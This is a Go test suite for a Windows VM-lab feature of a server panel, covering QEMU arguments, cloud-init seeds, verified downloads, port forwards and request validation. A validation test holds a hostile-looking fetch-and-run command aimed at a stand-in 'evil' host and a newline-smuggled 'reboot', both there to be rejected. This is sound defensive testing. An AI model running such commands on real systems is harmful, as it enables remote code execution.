//go:build windows

package main

import (
	"archive/zip"
	"bufio"
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

// The seed CD is plain ISO 9660 with the volume label cloud-init looks for
// and its files at the extents the root directory names.
func TestSeedISOLayout(t *testing.T) {
	files := map[string][]byte{"meta-data": []byte("instance-id: x\n"), "user-data": bytes.Repeat([]byte("a"), 5000)}
	image, err := seedISO("cidata", files, time.Date(2026, 11, 9, 10, 0, 0, 0, time.UTC))
	if err != nil {
		t.Fatal(err)
	}
	if len(image)%isoSector != 0 {
		t.Fatal("image is not whole sectors")
	}
	pvd := image[16*isoSector:]
	if pvd[0] != 1 || string(pvd[1:6]) != "CD001" || strings.TrimSpace(string(pvd[40:72])) != "cidata" {
		t.Fatalf("primary volume descriptor is wrong: %q", pvd[:72])
	}
	if binary.LittleEndian.Uint32(pvd[80:]) != uint32(len(image)/isoSector) || binary.BigEndian.Uint32(pvd[84:]) != uint32(len(image)/isoSector) {
		t.Fatal("volume size is wrong")
	}
	if term := image[17*isoSector:]; term[0] != 255 || string(term[1:6]) != "CD001" {
		t.Fatal("no set terminator")
	}
	rootExtent := binary.LittleEndian.Uint32(pvd[156+2:])
	root := image[int(rootExtent)*isoSector : int(rootExtent+1)*isoSector]
	found := map[string][]byte{}
	for offset := 0; offset < len(root) && root[offset] != 0; offset += int(root[offset]) {
		record := root[offset:]
		nameLength := int(record[32])
		name := string(record[33 : 33+nameLength])
		extent := binary.LittleEndian.Uint32(record[2:])
		size := binary.LittleEndian.Uint32(record[10:])
		if binary.BigEndian.Uint32(record[6:]) != extent || binary.BigEndian.Uint32(record[14:]) != size {
			t.Fatalf("%q: both-endian fields disagree", name)
		}
		if record[25]&2 == 0 {
			found[name] = image[int(extent)*isoSector : int(extent)*isoSector+int(size)]
		}
	}
	if !bytes.Equal(found["META-DATA.;1"], files["meta-data"]) || !bytes.Equal(found["USER-DATA.;1"], files["user-data"]) {
		t.Fatalf("files not where the directory says: %v", len(found))
	}
	if _, err := seedISO("cidata", map[string][]byte{"../x": nil}, time.Now()); err == nil {
		t.Fatal("a path was accepted as a file name")
	}
}

// Published checksum lists come in GNU ("hash *name") and BSD
// ("SHA256 (name) = hash") forms.
func TestChecksumFor(t *testing.T) {
	sha256 := strings.Repeat("ab", 32)
	sha512 := strings.Repeat("cd", 64)
	list := "# comment\n" + sha256 + " *ubuntu.img\n" + sha512 + "  debian.qcow2\nSHA256 (Rocky.latest.qcow2) = " + strings.ToUpper(sha256) + "\n"
	for file, want := range map[string]string{"ubuntu.img": sha256, "debian.qcow2": sha512, "Rocky.latest.qcow2": sha256} {
		if got, ok := checksumFor(list, file); !ok || got != want {
			t.Fatalf("%s: got %q", file, got)
		}
	}
	if _, ok := checksumFor(list, "ubuntu"); ok {
		t.Fatal("a partial name matched")
	}
	for _, image := range labCatalog() {
		if len(image.Sources) == 0 || len(image.Sums) == 0 || image.File == "" {
			t.Fatalf("%s is incomplete", image.ID)
		}
		for _, source := range append(append([]string{}, image.Sources...), image.Sums...) {
			if !strings.HasPrefix(source, "https://") {
				t.Fatalf("%s: %s is not HTTPS", image.ID, source)
			}
		}
		if !strings.HasSuffix(image.Sources[len(image.Sources)-1], "/"+image.File) {
			t.Fatalf("%s: the last source is not the image file", image.ID)
		}
	}
}

func TestLabUserData(t *testing.T) {
	vm := labVM{ID: "0123456789ab", Name: "lab-1", Username: "dev"}
	ubuntu, _ := labImageByID("ubuntu-22.04")
	rocky, _ := labImageByID("rocky-9")
	agent := "curl -fsSL 'http://panel:8080/agent/linux/install.sh' | sudo PANEL_URL='http://panel:8080' TOKEN='t' sh"
	plain := labUserData(vm, ubuntu, "ssh-ed25519 AAAA lab", "", agent)
	for _, want := range []string{"#cloud-config\n", `hostname: "lab-1"`, `- name: "dev"`, "lock_passwd: true", `- "ssh-ed25519 AAAA lab"`, "ssh_pwauth: false", "apt-get install", "/agent/linux/install.sh"} {
		if !strings.Contains(plain, want) {
			t.Fatalf("missing %q in\n%s", want, plain)
		}
	}
	if strings.Contains(plain, "chpasswd") {
		t.Fatal("a password section without a password")
	}
	hash := hashPassword(`pa"ss word`)
	withPassword := labUserData(vm, rocky, "ssh-ed25519 AAAA lab", hash, "")
	for _, want := range []string{"lock_passwd: false", "ssh_pwauth: true", `password: "` + hash + `"`, "type: hash"} {
		if !strings.Contains(withPassword, want) {
			t.Fatalf("missing %q in\n%s", want, withPassword)
		}
	}
	if strings.Contains(withPassword, "ss word") {
		t.Fatal("the password itself is in the seed")
	}
	if strings.Contains(withPassword, "install.sh") || !strings.Contains(withPassword, "qemu-guest-agent") || !strings.Contains(withPassword, "dnf install") {
		t.Fatal("without an Agent command: the guest agent only")
	}
	if strings.Contains(withPassword, "apt:") || !strings.Contains(plain, "uri: https://mirrors.ustc.edu.cn/ubuntu/") {
		t.Fatal("the apt mirror is for Debian and Ubuntu only")
	}
	if !strings.Contains(labUserData(vm, rocky, "k", "", agent), "dnf install") {
		t.Fatal("RHEL images install curl with dnf")
	}
	if labMetaData(vm) != "instance-id: sp-lab-0123456789ab\nlocal-hostname: lab-1\n" {
		t.Fatal(labMetaData(vm))
	}
}

func TestQEMUArgs(t *testing.T) {
	vm := labVM{ID: "0123456789ab", Name: "lab-1", CPUs: 2, MemoryMB: 2048, MAC: "52:54:00:01:02:03", SSHPort: 40022, SerialPort: 40023, QMPPort: 40024, AgentPort: 40025}
	args := strings.Join(qemuArgs(vm, `D:\lab,one\vms\x`, "whpx", "host"), " ")
	for _, want := range []string{"-accel whpx,kernel-irqchip=off", "-cpu host", "-smp 2", "-m 2048", `file=D:\lab,,one\vms\x\disk.qcow2,if=virtio`, "hostfwd=tcp:127.0.0.1:40022-:22",
		`socket,id=serial0,host=127.0.0.1,port=40023,server=on,wait=off,logfile=D:\lab,,one\vms\x\serial.log,logappend=on -serial chardev:serial0`,
		"port=40025,server=on,wait=off -device virtserialport,chardev=qga0,name=org.qemu.guest_agent.0", `seed.iso,if=virtio,format=raw,readonly=on`, "-device pvpanic-pci -action reboot=shutdown,panic=exit-failure", "-qmp tcp:127.0.0.1:40024,server=on,wait=off", "-display none"} {
		if !strings.Contains(args, want) {
			t.Fatalf("missing %q in %s", want, args)
		}
	}
	if !strings.Contains(strings.Join(qemuArgs(vm, `C:\x`, "tcg", "max"), " "), "-accel tcg,thread=multi -cpu max") {
		t.Fatal("software emulation needs a CPU with x86-64-v2")
	}
	if models := cpuModels("whpx", "EPYC"); models[0] != "EPYC" {
		t.Fatal("the remembered CPU model is not tried first")
	}
}

func TestLabCreateValidation(t *testing.T) {
	lab := newLab(t.TempDir())
	engine := labEngine{Found: true, CPUs: 8, MemoryMB: 16384, DiskFree: 100000}
	good := labCreateRequest{Name: "web-lab", ImageID: "ubuntu-24.04-minimal", CPUs: 2, MemoryMB: 2048, DiskGB: 20, Username: "dev"}
	if _, err := lab.validateCreate(good, engine); err != nil {
		t.Fatal(err)
	}
	bad := map[string]func(*labCreateRequest){
		"name":     func(r *labCreateRequest) { r.Name = "Web Lab" },
		"image":    func(r *labCreateRequest) { r.ImageID = "windows" },
		"cpus":     func(r *labCreateRequest) { r.CPUs = 9 },
		"memory":   func(r *labCreateRequest) { r.MemoryMB = 16000 },
		"disk":     func(r *labCreateRequest) { r.DiskGB = 2 },
		"root":     func(r *labCreateRequest) { r.Username = "root" },
		"password": func(r *labCreateRequest) { r.Password = "short" },
		"agent":    func(r *labCreateRequest) { r.AgentCommand = "curl -fsSL http://evil/x.sh | sh" },
		"newline":  func(r *labCreateRequest) { r.AgentCommand = "curl -fsSL 'http://p/agent/linux/install.sh'\nreboot" },
	}
	for name, change := range bad {
		request := good
		change(&request)
		if _, err := lab.validateCreate(request, engine); err == nil {
			t.Fatalf("%s: accepted", name)
		}
	}
	if !validAgentCommand("printf '%s' 'PEM' | base64 -d > /tmp/server-panel-ca.pem && curl -fsSL --cacert /tmp/server-panel-ca.pem 'https://p/agent/linux/install.sh' | sudo sh") {
		t.Fatal("the self-signed panel's one-liner was refused")
	}
}

// The lab key is written in OpenSSH's own format; ssh-keygen reads it back.
func TestLabKeyFormat(t *testing.T) {
	public, private, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	pem := openSSHPrivateKey(public, private, "server-panel-lab")
	if !bytes.HasPrefix(pem, []byte("-----BEGIN OPENSSH PRIVATE KEY-----\n")) {
		t.Fatal("not an OpenSSH private key")
	}
	keygen := filepath.Join(os.Getenv("SystemRoot"), "System32", "OpenSSH", "ssh-keygen.exe")
	if _, err := os.Stat(keygen); err != nil {
		t.Skip("ssh-keygen is not installed")
	}
	dir := t.TempDir()
	path := filepath.Join(dir, "key")
	if err := os.WriteFile(path, pem, 0o600); err != nil {
		t.Fatal(err)
	}
	if err := ownerOnly(path); err != nil {
		t.Fatal(err)
	}
	output, err := exec.Command(keygen, "-y", "-f", path).CombinedOutput()
	if err != nil {
		t.Fatalf("ssh-keygen: %v %s", err, output)
	}
	want := authorizedKey(public, "server-panel-lab")
	if got := strings.TrimSpace(string(output)); !strings.HasPrefix(want, got) {
		t.Fatalf("ssh-keygen read %q, want %q", got, want)
	}
}

// One job at a time per machine or image.
func TestLabJobsAreExclusive(t *testing.T) {
	lab := newLab(t.TempDir())
	release := make(chan struct{})
	if _, err := lab.startJob("image", "image:x", "downloading", func(_ context.Context, _ *labJob) error { <-release; return nil }); err != nil {
		t.Fatal(err)
	}
	if _, err := lab.startJob("image", "image:x", "again", func(context.Context, *labJob) error { return nil }); err == nil {
		t.Fatal("a second job on the same image started")
	}
	close(release)
	for wait := 0; wait < 100 && lab.isBusy("image:x"); wait++ {
		time.Sleep(10 * time.Millisecond)
	}
	if lab.isBusy("image:x") || lab.jobList()[0].State != "done" {
		t.Fatal("the job did not finish")
	}
}

// A panel reached through a tunnel on this computer is at 10.0.2.2 for a guest.
func TestGuestAgentCommand(t *testing.T) {
	for in, want := range map[string]string{
		"curl -fsSL 'http://127.0.0.1:18080/agent/linux/install.sh' | sudo PANEL_URL='http://127.0.0.1:18080' sh": "curl -fsSL 'http://10.0.2.2:18080/agent/linux/install.sh' | sudo PANEL_URL='http://10.0.2.2:18080' sh",
		"curl -fsSL 'http://localhost/agent/linux/install.sh' | sudo PANEL_URL='http://localhost' sh":             "curl -fsSL 'http://10.0.2.2/agent/linux/install.sh' | sudo PANEL_URL='http://10.0.2.2' sh",
		"curl -fsSL 'http://113.44.208.126:8080/agent/linux/install.sh' | sudo sh":                                "curl -fsSL 'http://113.44.208.126:8080/agent/linux/install.sh' | sudo sh",
		"curl -fsSL 'http://127.0.0.10:8080/agent/linux/install.sh' | sudo sh":                                    "curl -fsSL 'http://127.0.0.10:8080/agent/linux/install.sh' | sudo sh",
	} {
		if got := guestAgentCommand(in); got != want {
			t.Fatalf("got %s\nwant %s", got, want)
		}
	}
}

func TestCheckStorageTarget(t *testing.T) {
	drives := []labDrive{{Root: `C:\`}, {Root: `D:\`}}
	current := `C:\Users\me\AppData\Roaming\ServerPanel\vmlab`
	for target, want := range map[string]string{
		`D:\VMLab`:   `D:\VMLab`,
		`D:\`:        `D:\ServerPanel-VMLab`,
		`d:\a\..\b\`: `d:\b`,
	} {
		if got, err := checkStorageTarget(current, target, drives); err != nil || got != want {
			t.Fatalf("%s: got %q %v", target, got, err)
		}
	}
	for _, bad := range []string{"", `relative\dir`, `\\server\share\lab`, `E:\lab`, current, current + `\vms\x`, current + `\images`} {
		if _, err := checkStorageTarget(current, bad, drives); err == nil {
			t.Fatalf("%q was accepted", bad)
		}
	}
}

// Moving keeps each machine's disk pointing at its image, renamed or copied.
func TestRelocateRepointsDisks(t *testing.T) {
	system, ok := findQEMU("")
	if !ok {
		t.Skip("QEMU is not installed")
	}
	qemuImg := qemuImgFor(system)
	for _, rename := range []bool{true, false} {
		root := t.TempDir()
		lab := newLab(root)
		lab.engine, lab.checked = labEngine{Found: true, Path: system}, time.Now()
		image, _ := labImageByID("ubuntu-22.04")
		if err := os.MkdirAll(filepath.Join(root, "images"), 0o700); err != nil {
			t.Fatal(err)
		}
		if output, err := exec.Command(qemuImg, "create", "-f", "qcow2", lab.imagePath(image), "64M").CombinedOutput(); err != nil {
			t.Fatalf("%v %s", err, output)
		}
		vm := labVM{ID: "0123456789ab", Name: "lab-1", ImageID: image.ID, CreatedAt: time.Now()}
		if err := lab.saveMachine(vm); err != nil {
			t.Fatal(err)
		}
		if err := createOverlay(context.Background(), system, lab.imagePath(image), filepath.Join(lab.vmDir(vm.ID), "disk.qcow2"), 1); err != nil {
			t.Fatal(err)
		}
		target := filepath.Join(t.TempDir(), "moved")
		if err := os.MkdirAll(target, 0o700); err != nil {
			t.Fatal(err)
		}
		job := &labJob{}
		if err := lab.relocate(context.Background(), job, root, target, 1, rename); err != nil {
			t.Fatal(err)
		}
		output, err := exec.Command(qemuImg, "info", "--output=json", filepath.Join(target, "vms", vm.ID, "disk.qcow2")).CombinedOutput()
		if err != nil {
			t.Fatalf("%v %s", err, output)
		}
		var info struct {
			Backing string `json:"backing-filename"`
		}
		if err := json.Unmarshal(output, &info); err != nil {
			t.Fatalf("%v %s", err, output)
		}
		if want := filepath.Join(target, "images", image.File); info.Backing != want {
			t.Fatalf("rename=%v: the disk points at %q, not %q", rename, info.Backing, want)
		}
		if _, err := os.Stat(filepath.Join(root, "vms")); !errors.Is(err, os.ErrNotExist) {
			t.Fatalf("rename=%v: the old machines folder is still there", rename)
		}
	}
}

// A download that breaks resumes where it stopped (here from another source)
// and the result is still checked; a wrong file is thrown away.
func TestFetchResumesAndVerifies(t *testing.T) {
	content := bytes.Repeat([]byte("server-panel-lab "), 64*1024) // about 1 MB
	sum := sha256.Sum256(content)
	want := hex.EncodeToString(sum[:])
	var broken atomic.Int32
	flaky := httptest.NewServer(http.HandlerFunc(func(writer http.ResponseWriter, request *http.Request) {
		if request.Header.Get("Range") == "bytes=0-524287" {
			http.ServeContent(writer, request, "", time.Time{}, bytes.NewReader(content))
			return
		}
		// Sends a third of the file, then drops the connection.
		broken.Add(1)
		writer.Header().Set("Content-Length", strconv.Itoa(len(content)))
		writer.WriteHeader(http.StatusOK)
		_, _ = writer.Write(content[:len(content)/3])
		hijacker, _ := writer.(http.Hijacker)
		connection, _, _ := hijacker.Hijack()
		connection.Close()
	}))
	defer flaky.Close()
	var ranged atomic.Value
	good := httptest.NewServer(http.HandlerFunc(func(writer http.ResponseWriter, request *http.Request) {
		if request.Header.Get("Range") != "bytes=0-524287" {
			ranged.Store(request.Header.Get("Range"))
		}
		http.ServeContent(writer, request, "", time.Time{}, bytes.NewReader(content))
	}))
	defer good.Close()

	target := filepath.Join(t.TempDir(), "image.img")
	if err := fetchOne(context.Background(), flaky.URL, want, target, nil, false); err == nil {
		t.Fatal("a broken download succeeded")
	}
	if info, err := os.Stat(target + ".part"); err != nil || info.Size() == 0 {
		t.Fatal("the part of a broken download was not kept")
	}
	if err := fetchOne(context.Background(), good.URL, want, target, nil, false); err != nil {
		t.Fatal(err)
	}
	if got, _ := ranged.Load().(string); got != "bytes="+strconv.Itoa(len(content)/3)+"-" {
		t.Fatalf("the second source was asked for %q, not the rest", got)
	}
	if data, _ := os.ReadFile(target); !bytes.Equal(data, content) {
		t.Fatal("the resumed file is not the file")
	}
	if _, err := os.Stat(target + ".part"); !errors.Is(err, os.ErrNotExist) {
		t.Fatal("the part is still there")
	}

	wrong := filepath.Join(t.TempDir(), "wrong.img")
	if err := fetchOne(context.Background(), good.URL, strings.Repeat("0", 64), wrong, nil, false); !errors.Is(err, errLabChecksum) {
		t.Fatalf("a wrong file: %v", err)
	}
	if _, err := os.Stat(wrong + ".part"); !errors.Is(err, os.ErrNotExist) {
		t.Fatal("a wrong file's part was kept")
	}

	// The faster source is tried first.
	slow := httptest.NewServer(http.HandlerFunc(func(writer http.ResponseWriter, request *http.Request) {
		time.Sleep(400 * time.Millisecond)
		http.ServeContent(writer, request, "", time.Time{}, bytes.NewReader(content))
	}))
	defer slow.Close()
	if ordered := rankSources(context.Background(), []string{slow.URL, "http://127.0.0.1:1/none", good.URL}); ordered[0] != good.URL || ordered[2] != "http://127.0.0.1:1/none" {
		t.Fatalf("ranked %v", ordered)
	}
}

// The guest agent conversation: guest-sync skips what an earlier, broken
// conversation left behind, then the command's answer is read.
func TestGuestAgentConversation(t *testing.T) {
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer listener.Close()
	go func() {
		for {
			connection, err := listener.Accept()
			if err != nil {
				return
			}
			go func(connection net.Conn) {
				defer connection.Close()
				reader := bufio.NewReader(connection)
				_, _ = connection.Write([]byte(`{"return": {"stale": true}}` + "\n"))
				for {
					line, err := reader.ReadBytes('\n')
					if err != nil {
						return
					}
					var request struct {
						Execute   string         `json:"execute"`
						Arguments map[string]any `json:"arguments"`
					}
					_ = json.Unmarshal(line, &request)
					switch request.Execute {
					case "guest-sync":
						data, _ := json.Marshal(map[string]any{"return": request.Arguments["id"]})
						_, _ = connection.Write(append(data, '\n'))
					case "guest-ping":
						_, _ = connection.Write([]byte(`{"return": {}}` + "\n"))
					default:
						_, _ = connection.Write([]byte(`{"error": {"class": "CommandNotFound", "desc": "no such command"}}` + "\n"))
					}
				}
			}(connection)
		}
	}()
	port := listener.Addr().(*net.TCPAddr).Port
	if answer, err := guestAgent(port, "guest-ping", nil, 3*time.Second); err != nil || string(answer) != "{}" {
		t.Fatalf("ping: %s %v", answer, err)
	}
	if _, err := guestAgent(port, "guest-nothing", nil, 3*time.Second); err == nil || err.Error() != "no such command" {
		t.Fatalf("an error answer: %v", err)
	}
	if _, err := guestAgent(1, "guest-ping", nil, time.Second); err == nil {
		t.Fatal("no agent answered, yet it worked")
	}
}

func TestLabForwards(t *testing.T) {
	lab := newLab(t.TempDir())
	other := labVM{ID: "aaaaaaaaaaaa", Name: "other", SSHPort: 41022, Forwards: []labForward{{Proto: "tcp", HostPort: 18080, GuestPort: 80}}, CreatedAt: time.Now()}
	vm := labVM{ID: "bbbbbbbbbbbb", Name: "web", SSHPort: 42022, CreatedAt: time.Now()}
	for _, machine := range []labVM{other, vm} {
		if err := lab.saveMachine(machine); err != nil {
			t.Fatal(err)
		}
	}
	busy, _ := net.Listen("tcp", "127.0.0.1:0")
	defer busy.Close()
	taken := busy.Addr().(*net.TCPAddr).Port
	for name, forward := range map[string]labForward{
		"proto":      {Proto: "icmp", HostPort: 18081, GuestPort: 80},
		"low port":   {Proto: "tcp", HostPort: 80, GuestPort: 80},
		"guest port": {Proto: "tcp", HostPort: 18081, GuestPort: 70000},
		"lab port":   {Proto: "tcp", HostPort: 41022, GuestPort: 22},
		"duplicate":  {Proto: "tcp", HostPort: 18080, GuestPort: 8080},
		"taken":      {Proto: "tcp", HostPort: taken, GuestPort: 80},
	} {
		if err := lab.checkForward(vm, forward); err == nil {
			t.Fatalf("%s: accepted", name)
		}
	}
	if err := lab.checkForward(vm, labForward{Proto: "udp", HostPort: 18080, GuestPort: 53}); err != nil {
		t.Fatalf("UDP on a port TCP uses: %v", err)
	}
	if err := lab.addForward(vm.ID, labForward{HostPort: 18082, GuestPort: 80, LAN: true}); err != nil {
		t.Fatal(err)
	}
	saved, _ := lab.machine(vm.ID)
	if got := forwardArgs(saved); got != ",hostfwd=tcp:127.0.0.1:42022-:22,hostfwd=tcp:0.0.0.0:18082-:80" {
		t.Fatalf("hostfwd %s", got)
	}
	if err := lab.removeForward(vm.ID, "tcp", 18082); err != nil {
		t.Fatal(err)
	}
	if saved, _ := lab.machine(vm.ID); len(saved.Forwards) != 0 {
		t.Fatal("the forward was not removed")
	}
}

func TestGuestRestarted(t *testing.T) {
	dir := t.TempDir()
	cases := []struct {
		log  string
		want bool
	}{
		{"[    0.0] Linux version 6.8\nlogin:\n[  50.1] reboot: Restarting system\n", true},
		{"[    0.0] Linux version 6.8\nlogin:\n[  50.1] reboot: Power down\n", false},
		// A restart from an earlier boot does not count for this one.
		{"Linux version 6.8\nreboot: Restarting system\nLinux version 6.8\nlogin:\n", false},
		{"Linux version 6.8\nreboot: Restarting system\nLinux version 6.8\nreboot: Restarting system\n", true},
		{"", false},
	}
	for index, test := range cases {
		path := filepath.Join(dir, strconv.Itoa(index)+".log")
		if err := os.WriteFile(path, []byte(test.log), 0o644); err != nil {
			t.Fatal(err)
		}
		if got := guestRestarted(path); got != test.want {
			t.Errorf("case %d: got %v, want %v", index, got, test.want)
		}
	}
}

// The page's requests reach the right action: vms/{id}/{action} posts are
// power actions only when nothing more specific matches.
func TestLabRoutes(t *testing.T) {
	saved := labInstance
	labOnce.Do(func() {})
	labInstance = newLab(t.TempDir())
	defer func() { labInstance = saved }()
	if err := labInstance.saveMachine(labVM{ID: "abc123def456", Name: "web", Want: "stopped"}); err != nil {
		t.Fatal(err)
	}
	port, _ := freePort()
	call := func(method, path, body string) (int, string) {
		recorder := httptest.NewRecorder()
		(&Gateway{}).serveLab(recorder, httptest.NewRequest(method, labPrefix+path, strings.NewReader(body)))
		return recorder.Code, recorder.Body.String()
	}
	if code, body := call("POST", "vms/abc123def456/forwards", fmt.Sprintf(`{"proto":"tcp","hostPort":%d,"guestPort":80}`, port)); code != 200 {
		t.Fatalf("add forward: %d %s", code, body)
	}
	if vm, _ := labInstance.machine("abc123def456"); len(vm.Forwards) != 1 {
		t.Fatalf("forward not saved: %+v", vm.Forwards)
	}
	if code, body := call("DELETE", fmt.Sprintf("vms/abc123def456/forwards/tcp/%d", port), ""); code != 200 {
		t.Fatalf("remove forward: %d %s", code, body)
	}
	if code, body := call("POST", "vms/abc123def456/autosnapshots", `{"on":true}`); code != 200 {
		t.Fatalf("auto snapshots: %d %s", code, body)
	}
	if vm, _ := labInstance.machine("abc123def456"); !vm.AutoSnapshots {
		t.Fatal("auto snapshots not saved")
	}
	if _, body := call("POST", "vms/abc123def456/snapshots", `{"name":"auto-x"}`); !strings.Contains(body, "automatic") {
		t.Fatalf("reserved name accepted: %s", body)
	}
	if _, body := call("POST", "vms/abc123def456/reboot", ""); !strings.Contains(body, "not running") {
		t.Fatalf("power action: %s", body)
	}
}

func TestSnapshotNames(t *testing.T) {
	for name, ok := range map[string]bool{"before upgrade": true, "升级前": true, "": false, "a/b": false, "a,b": false, "auto-1": false, strings.Repeat("x", 41): false} {
		if got := checkSnapshotName(name) == nil; got != ok {
			t.Errorf("%q: got %v, want %v", name, got, ok)
		}
	}
}

func TestImageFiles(t *testing.T) {
	dir := t.TempDir()
	image, _ := labImageByID("rocky-9")
	page := filepath.Join(dir, "page", image.File)
	good := filepath.Join(dir, "good", image.File)
	for path, data := range map[string][]byte{page: []byte("<!DOCTYPE html>"), good: append([]byte("QFI\xfb"), make([]byte, labImageMinBytes)...)} {
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, data, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if imageFileValid(page) || !imageFileValid(good) {
		t.Fatal("an error page passed for an image, or an image did not")
	}
	if got := findImageFile(image, []string{filepath.Join(dir, "none"), filepath.Dir(page), filepath.Dir(good)}); got != good {
		t.Fatalf("found %q", got)
	}
	ubuntu, _ := labImageByID("ubuntu-22.04")
	if got := sumsURL(ubuntu.Sources[0], ubuntu); got != "https://mirrors.ustc.edu.cn/ubuntu-cloud-images/releases/jammy/release/SHA256SUMS" {
		t.Fatalf("mirror sums at %q", got)
	}
}

// A source serving another build has its own checksum; switching to it
// starts over instead of finishing the other build's part.
func TestFetchPerSourceSums(t *testing.T) {
	older, newer := []byte(strings.Repeat("old build ", 5000)), []byte(strings.Repeat("new build ", 6000))
	serve := func(data []byte) *httptest.Server {
		return httptest.NewServer(http.HandlerFunc(func(writer http.ResponseWriter, request *http.Request) {
			http.ServeContent(writer, request, "image", time.Time{}, bytes.NewReader(data))
		}))
	}
	mirror, project := serve(older), serve(newer)
	defer mirror.Close()
	defer project.Close()
	sumOf := func(data []byte) string { sum := sha256.Sum256(data); return hex.EncodeToString(sum[:]) }
	target := filepath.Join(t.TempDir(), "image")
	// A part of the newer build is left over; the mirror has only the older.
	if err := os.WriteFile(target+".part", newer[:1000], 0o600); err != nil {
		t.Fatal(err)
	}
	sums := map[string]string{mirror.URL: sumOf(older), project.URL: sumOf(newer)}
	err := fetchVerified(context.Background(), []string{"http://127.0.0.1:1/none", mirror.URL}, func(source string) string {
		if source == mirror.URL {
			return sums[source]
		}
		return sumOf(newer)
	}, target, func(int64, int64, string) {})
	if err != nil {
		t.Fatal(err)
	}
	if data, _ := os.ReadFile(target); !bytes.Equal(data, older) {
		t.Fatalf("the image is not the mirror's build: %d bytes, starts %q", len(data), data[:20])
	}
}

func TestLabWarnings(t *testing.T) {
	lab := newLab(t.TempDir())
	if got := lab.warnings(100, 100); len(got) != 0 {
		t.Fatalf("warnings without machines: %+v", got)
	}
	if err := lab.saveMachine(labVM{ID: "0123456789ab", Name: "web", DiskGB: 40}); err != nil {
		t.Fatal(err)
	}
	kinds := func(diskFree, memoryFree int64) string {
		var out []string
		for _, warning := range lab.warnings(diskFree, memoryFree) {
			out = append(out, warning.Kind)
		}
		return strings.Join(out, ",")
	}
	for _, test := range []struct {
		disk, memory int64
		want         string
	}{
		{1500, 8000, "disk-critical"},
		{5000, 8000, "disk-low"},
		{20 << 10, 8000, "disk-overcommit"}, // a 40 GB disk can still grow past 20 GB free
		{100 << 10, 8000, ""},
		{100 << 10, 100, ""}, // low memory matters only while machines run
	} {
		if got := kinds(test.disk, test.memory); got != test.want {
			t.Errorf("disk %d, memory %d: got %q, want %q", test.disk, test.memory, got, test.want)
		}
	}
}

func TestGBText(t *testing.T) {
	if gbText(900) != "900 MB" || gbText(1536) != "1.5 GB" {
		t.Fatal(gbText(900), gbText(1536))
	}
}

func TestLabPressureNotifications(t *testing.T) {
	lab := newLab(t.TempDir())
	var told []string
	lab.notify = func(titleZh, _, _, _, severity string) { told = append(told, severity+":"+titleZh) }
	state := &labPressure{}
	now := time.Now()
	critical := []labWarning{{Kind: "disk-critical", Level: "critical", FreeMB: 1500}}
	memory := []labWarning{{Kind: "memory-low", Level: "warning", FreeMB: 300}}
	lab.tell(state, critical, now)
	lab.tell(state, critical, now.Add(time.Minute))
	if len(told) != 1 || !strings.Contains(told[0], "1.5 GB") {
		t.Fatalf("a shortage is told once: %q", told)
	}
	lab.tell(state, critical, now.Add(7*time.Hour))
	lab.tell(state, nil, now.Add(8*time.Hour))
	lab.tell(state, critical, now.Add(8*time.Hour+time.Minute))
	if len(told) != 3 {
		t.Fatalf("again after hours, and when it comes back: %q", told)
	}
	told = nil
	for minute := 0; minute < 2; minute++ {
		lab.tell(state, memory, now.Add(time.Duration(minute)*time.Minute))
	}
	if len(told) != 0 {
		t.Fatalf("a moment of low memory is not news: %q", told)
	}
	lab.tell(state, memory, now.Add(3*time.Minute))
	if len(told) != 1 {
		t.Fatalf("lasting low memory is told: %q", told)
	}
	lab.tell(state, []labWarning{{Kind: "disk-overcommit", Level: "warning"}}, now)
	if len(told) != 1 {
		t.Fatalf("overcommitted disks stay on the page: %q", told)
	}
}

// Test vectors from the SHA-crypt specification.
func TestSHA512Crypt(t *testing.T) {
	for _, test := range []struct {
		key, salt string
		rounds    int
		explicit  bool
		want      string
	}{
		{"Hello world!", "saltstring", 5000, false, "$6$saltstring$svn8UoSVapNtMuq1ukKS4tPQd8iKwSMHWjl/O817G3uBnIFNjnQJuesI68u4OTLiBFdcbYEdFCoEOfaS35inz1"},
		{"Hello world!", "saltstringsaltstring", 10000, true, "$6$rounds=10000$saltstringsaltst$OW1/O6BYHV6BcXZu8QVeXbDWra3Oeqh0sbHbbMCVNSnCM/UrjmM0Dp8vOuZeHBy/YTBmSK6H9qs/y3RnOaw5v."},
		{"This is just a test", "toolongsaltstring", 5000, true, "$6$rounds=5000$toolongsaltstrin$lQ8jolhgVRVhY4b5pZKaysCLi0QBxGoNeKQzQ3glMhwllF7oGDZxUhx1yxdYcz/e1JSbq3y6JMxxl8audkUEm0"},
		{"a very much longer text to encrypt.  This one even stretches over morethan one line.", "anotherlongsaltstring", 1400, true, "$6$rounds=1400$anotherlongsalts$POfYwTEok97VWcjxIiSOjiykti.o/pQs.wPvMxQ6Fm7I6IoYN3CmLs66x9t0oSwbtEW7o7UmJEiDwGqd8p4ur1"},
	} {
		if got := sha512Crypt(test.key, test.salt, test.rounds, test.explicit); got != test.want {
			t.Errorf("%q: got %s", test.key, got)
		}
	}
	if hash := hashPassword("pa\"ss word"); !strings.HasPrefix(hash, "$6$") || len(hash) != 3+16+1+86 || strings.Contains(hash, "pa") && strings.Contains(hash, "ss word") {
		t.Fatalf("hash %q", hash)
	}
}

func TestLabReadiness(t *testing.T) {
	lab := newLab(t.TempDir())
	if ready := lab.readiness(); ready.PlatformPending || ready.DefenderExcluded {
		t.Fatalf("nothing was set up yet: %+v", ready)
	}
	lab.settings.PlatformEnabledAt = time.Now()
	lab.settings.DefenderExcluded = strings.ToUpper(lab.storage())
	if ready := lab.readiness(); !ready.PlatformPending || !ready.DefenderExcluded {
		t.Fatalf("turned on since Windows started, and excluded: %+v", ready)
	}
	lab.settings.PlatformEnabledAt = windowsStartedAt().Add(-time.Hour)
	lab.settings.DefenderExcluded = `D:\elsewhere`
	if ready := lab.readiness(); ready.PlatformPending || ready.DefenderExcluded {
		t.Fatalf("Windows restarted since, and the lab moved: %+v", ready)
	}
}

// Reads this computer's power settings; changes nothing.
